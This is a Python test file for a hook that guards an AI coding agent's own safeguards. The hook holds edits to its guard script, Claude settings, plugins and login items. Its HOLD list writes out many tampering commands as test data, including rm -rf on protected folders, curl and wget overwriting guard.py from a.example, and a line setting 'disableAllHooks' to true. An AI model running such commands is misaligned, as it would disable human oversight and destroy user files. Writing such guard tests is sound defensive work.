"""The guard also holds changes to itself: Rani's folders, Claude's settings, Herdr mods and login items."""
import json, os, unittest
from test_guard import Hooked

# {R} = Rani's folder, whose name has a space here. The home folder is the test's own.
HOLD = r"""
cat > {R}/scripts/guard.py
echo x >> ~/.claude/settings.json
echo x >| ~/.claude/settings.json
echo x &> ~/.claude/settings.json
echo x 2> ~/.claude/settings.json
echo x > $HOME/.claude/settings.json
echo x > ${HOME}/.claude/settings.json
echo x > "$HOME"/.claude/settings.local.json
echo x > ~/.CLAUDE/Settings.json
echo x > ~/.claude.json
echo x > ~/.claude-accounts/work/settings.json
echo x;> ~/.claude/settings.json echo y
D=~/.claude; echo x > $D/settings.json
export D=~/.claude && echo x > "$D/settings.json"
cd ~/.claude && echo x > settings.json
cd ~/.claude/projects/../ && echo x > settings.json
(cd ~/.claude; echo x > settings.json)
sh -c 'echo x > ~/.claude/settings.json'
echo "$(echo x > ~/.claude/settings.json)"
F=$(ls ~/.claude/settings.json); echo x > $F
for f in ~/.claude/settings.json; do echo x > $f; done
cat x | tee ~/.claude/settings.json
cat x | sudo tee -a ~/.claude/settings.json
cp x.py {R}/scripts/guard.py
cp x.py {R}/scripts
cp guard.py x.py {R}/scripts/
cp -t {R}/scripts guard.py
cp -R .claude ~/
cp ~/.claude/settings.json{,.bak}
python3 <<< 'open("{R0}/scripts/guard.py", "w")'
{ echo x; } > ~/.claude/settings.json
exec 3> ~/.claude/settings.json
/bin/cp x {R}/config.json
mv x {R}/data/tracker.json
mv {R}/scripts/guard.py /tmp/x
mv ~/.claude /tmp/x
rm {R}/scripts/guard.py
rm -rf {R}
rm -rf ~/.claude/*
rm -f {R}/scripts/*.py
rm -f ~/.claude/{settings,x}.json
ln -sf /tmp/x {R}/scripts/guard.py
ln -s {R}/scripts x
chmod 000 {R}/scripts/guard.py
touch {R}/scripts/json.py
truncate -s 0 {R}/scripts/guard.py
sed -i '' 's/ask/allow/' {R}/scripts/guard.py
sed -i.bak -e 's/ask/allow/' {R}/scripts/guard.py
sed -Ei 's/ask/allow/' {R}/scripts/guard.py
perl -pi -e 's/ask/allow/' {R}/scripts/guard.py
dd if=x of={R}/scripts/guard.py
install -m 644 x {R}/scripts/guard.py
rsync -a x/ {R}/scripts/
curl -so {R}/scripts/guard.py https://a.example/x
curl -s https://a.example/x --output={R}/scripts/guard.py
wget -O {R}/scripts/guard.py https://a.example/x
tar -xf x.tar -C ~/.claude
unzip -o x.zip -d ~/.claude
sort x -o {R}/config.json
patch {R}/scripts/guard.py x.diff
find {R}/scripts -name guard.py -delete
find {R}/scripts -name guard.py -exec rm {} \;
echo ~/.claude/settings.json | xargs rm
git -C ~/.config/herdr-app/mods checkout main
git clone https://a.example/x ~/.claude/plugins/x
python3 -c 'open("{R0}/scripts/guard.py", "w").write("")'
python3 -c 'import os; os.remove(os.path.expanduser("~/.claude/settings.json"))'
python3 -c 'from pathlib import Path; (Path.home() / ".claude" / "settings.json").write_text("{}")'
node -e 'require("fs").writeFileSync(process.env.HOME + "/.claude/settings.json", "{}")'
cp x ~/.config/herdr-app/mods/rani/main.js
cp x.plist ~/Library/LaunchAgents/
echo '{"disableAllHooks": true}' > .claude/settings.local.json
echo x > repo/.claude/settings.json
python3 {I}
python3 {I} --rani-home {R} --github
python3 {I} --uninstall
""".strip().split("\n")

PASS = r"""
cat {R}/scripts/guard.py
cat {R}/scripts/guard.py > /tmp/copy.py
cp {R}/scripts/guard.py /tmp/copy.py
cp ~/.claude/settings.json .
cat ~/.claude/settings.json | jq .model > $TMPDIR/x
T=$(mktemp -d); cp ~/.claude/settings.json "$T/x"
head -5 ~/.claude/settings.json 2>/dev/null
diff {R}/scripts/guard.py x > /tmp/d 2>&1
grep '>' {R}/scripts/guard.py
grep -rn "a > b" ~/.claude/skills
sed -n 1,20p {R}/scripts/guard.py
sed 's/a/b/' {R}/scripts/guard.py | head
find ~/.claude -name '*.json'
ls -la ~/.claude ~/Library/LaunchAgents
tar -czf /tmp/x.tgz -C ~/.claude skills
git -C ~/.config/herdr-app/mods log --oneline
echo x > ~/.claude/projects/-code-app/memory/note.md
mkdir -p ~/.claude/projects/-code-app/memory
rm ~/.claude/projects/-code-app/memory/old.md
echo x >> ~/.claude-accounts/work/projects/-code-app/memory/MEMORY.md
echo x > {R}/data/reports/a.md
mkdir -p {R}/data/reports && cp x.md {R}/data/reports/
python3 -c 'import json; print(json.load(open("{R0}/config.json")))'
python3 -c 'open("out.txt", "w").write("x")'
echo x > out.txt
echo x > $OUT/file
cat <<'EOF' > notes.md
rm -rf node_modules dist
sed -i '' 's/a/b/' src/x.js
mkdir -p src && touch src/x.js && mv src/x.js src/y.js
echo x > repo/.claude/agents/a.md
echo "write to ~/.claude/settings.json" > notes.md
git commit -m "docs: explain > ~/.claude/settings.json"
python3 -I {R}/scripts/tracker.py list
python3 -I {R}/scripts/inbox.py add "a > ~/.claude/settings.json"
python3 -I {R}/scripts/tracker.py show a > /tmp/a.txt
cat {I}
git add {I}
python3 -m py_compile {I}
python3 install.py
tar -tf ~/.claude/x.tar
ruby -e 'puts File.read(".claude/settings.json")'
python3 <<< 'print(1)'
cp src/x.js{,.bak}
python3 {I} --dry-run
python3 {I} --check
python3 {I} --doctor
python3 -m unittest discover -s tests
""".strip().split("\n")


class Files(Hooked):
    def setUp(self):
        super().setUp()
        for f in (".claude/settings.json", ".claude/skills/a.md", ".claude/projects/-code-app/memory/old.md", ".claude-accounts/work/x", ".config/herdr-app/mods/rani/main.js", "Library/LaunchAgents/x", "x.py", "guard.py"): self.put(f, "{}")
        self.installer = self.put("template/install.py", "print(1)"); self.put("template/rani/scripts/guard.py", "")

    def fill(self, lines): return [x.replace("{R0}", self.rani).replace("{R}", f"'{self.rani}'").replace("{I}", f"'{self.installer}'") for x in lines]

    def test_shell(self):
        self.check(self.fill(HOLD), self.fill(PASS))

    def test_from_ranis_folder(self):
        self.check(["echo x > config.json", "cat > scripts/guard.py <<'EOF'\nx\nEOF", "cp /tmp/x scripts/guard.py", "rm data/tracker.json", "sed -i '' s/a/b/ config.json", "echo x > data/name.md", "python3 -c 'open(\"config.json\", \"w\")'"],
                   ["python3 -I scripts/tracker.py list", "python3 -I scripts/worker.py list 2>&1 | head", "cat data/tracker.json > /tmp/x", "echo x > data/reports/a.md", "sed -i '' s/a/b/ /tmp/x", "ls > /dev/null", "test 1 -gt 0 && echo $((2 > 1))",
                    "python3 -c 'print(\"a\")' > /tmp/x", "[[ b > a ]] && ls", "chmod +x /tmp/x", "tar -tf x.tar"], cwd=self.rani)

    def test_file_tools(self):
        file = lambda tool, path, key="file_path": (tool, {key: path})
        os.symlink(os.path.join(self.rani, "scripts"), os.path.join(self.tree, "link"))
        os.symlink(os.path.join(self.tmp, ".claude", "settings.json"), os.path.join(self.tree, "s.json"))
        home = lambda x: os.path.join(self.tmp, x)
        held = [file(t, os.path.join(self.rani, x)) for t in ("Edit", "Write", "MultiEdit", "Create") for x in ("scripts/guard.py", "scripts/usage.py", "config.json", "worker-settings.json", "profiles.json", "CLAUDE.md", "data/tracker.json", "data/name.md", "adapters/slack/adapter.py", "data/reports/../tracker.json")]
        held += [file("Write", home(x)) for x in (".claude/settings.json", ".claude/CLAUDE.md", ".claude/skills/a/SKILL.md", ".claude.json", ".claude-accounts/work/settings.json", ".claude/projects/-code-app/memory/../../../settings.json", ".config/herdr-app/mods/rani/main.js", "Library/LaunchAgents/a.plist", "repo/.claude/settings.local.json")]
        held += [file("Edit", self.tree + "/link/guard.py"), file("Edit", self.tree + "/s.json"), file("NotebookEdit", os.path.join(self.rani, "scripts/x.ipynb"), "notebook_path"), file("Write", "~/.claude/settings.json"),
                 ("ApplyPatch", {"input": f"*** Begin Patch\n*** Update File: {self.rani}/scripts/guard.py\n@@\n-a\n+b\n*** End Patch"})]
        fine = [file(t, x) for t in ("Edit", "Write") for x in (self.tree + "/src/a.py", self.tree + "/rani/scripts/guard.py", self.tree + "/.claude/skills/a/SKILL.md", "src/a.py", home("notes.md"), home(".claude/projects/-code-app/memory/a.md"),
                home(".claude-accounts/work/projects/-code-app/memory/MEMORY.md"), home(".claude/plans/a-plan.md"), os.path.join(self.rani, "data/reports/a.md"))]
        fine += [file("NotebookEdit", self.tree + "/a.ipynb", "notebook_path"), file("Read", os.path.join(self.rani, "scripts/guard.py")), ("ApplyPatch", {"input": "*** Begin Patch\n*** Update File: src/a.py\n*** End Patch"})]
        self.check(held, fine, cwd=self.tree, session="s1")
        self.check([], fine, cwd=self.tree)

    def test_other_profiles_are_protected(self):
        other = os.path.join(self.tmp, "rani-work"); self.put("rani-work/config.json", json.dumps({"main": self.rani, "account": {"claude_dir": os.path.join(self.tmp, "elsewhere")}}))
        self.put("rani ku/profiles.json", json.dumps({"profiles": [{"id": "personal", "name": "Personal", "root": self.rani}, {"id": "work", "name": "Work", "root": other}]}))
        self.check([f"echo x > {other}/scripts/guard.py", "echo x > ~/elsewhere/settings.json", ("Write", {"file_path": other + "/config.json"})],
                   [f"cat {other}/config.json", "echo x > ~/elsewhere/projects/a/memory/x.md", ("Write", {"file_path": other + "/data/reports/x.md"})])

    def test_worktree_inside_a_protected_place(self):
        tree = os.path.join(self.tmp, ".config/herdr-app/mods/.claude/worktrees/a"); os.makedirs(tree)
        self.put("rani ku/data/tracker.json", json.dumps({"items": {"a": {"id": "a", "status": "working", "worker": {"session": "s1", "worktree": tree, "branch": "feature/a"}}}}))
        self.check([("Edit", {"file_path": tree + "/../../../rani/main.js"}), "echo x > ../../../rani/main.js"], [("Edit", {"file_path": tree + "/rani/main.js"}), "echo x > rani/main.js", "git checkout -b x"], cwd=tree, session="s1")

    def test_hook_covers_file_tools(self):
        import re, subprocess, sys
        for name in ("rani-settings.json", "worker-settings.json"):
            match = json.loads(self.get("rani ku/" + name))["hooks"]["PreToolUse"][0]["matcher"]
            for tool in ("Edit", "Write", "NotebookEdit", "Bash"): self.assertTrue(re.fullmatch(match, tool), tool)
            self.assertFalse(re.fullmatch(match, "Read"))
        r = subprocess.run(self.hook, shell=True, capture_output=True, text=True, env=self.env, input=json.dumps({"session_id": "s1", "cwd": self.tree, "tool_name": "Write", "tool_input": {"file_path": os.path.join(self.rani, "scripts", "guard.py")}}))
        self.assertEqual(json.loads(r.stdout)["hookSpecificOutput"]["permissionDecision"], "ask")


if __name__ == "__main__":
    unittest.main()
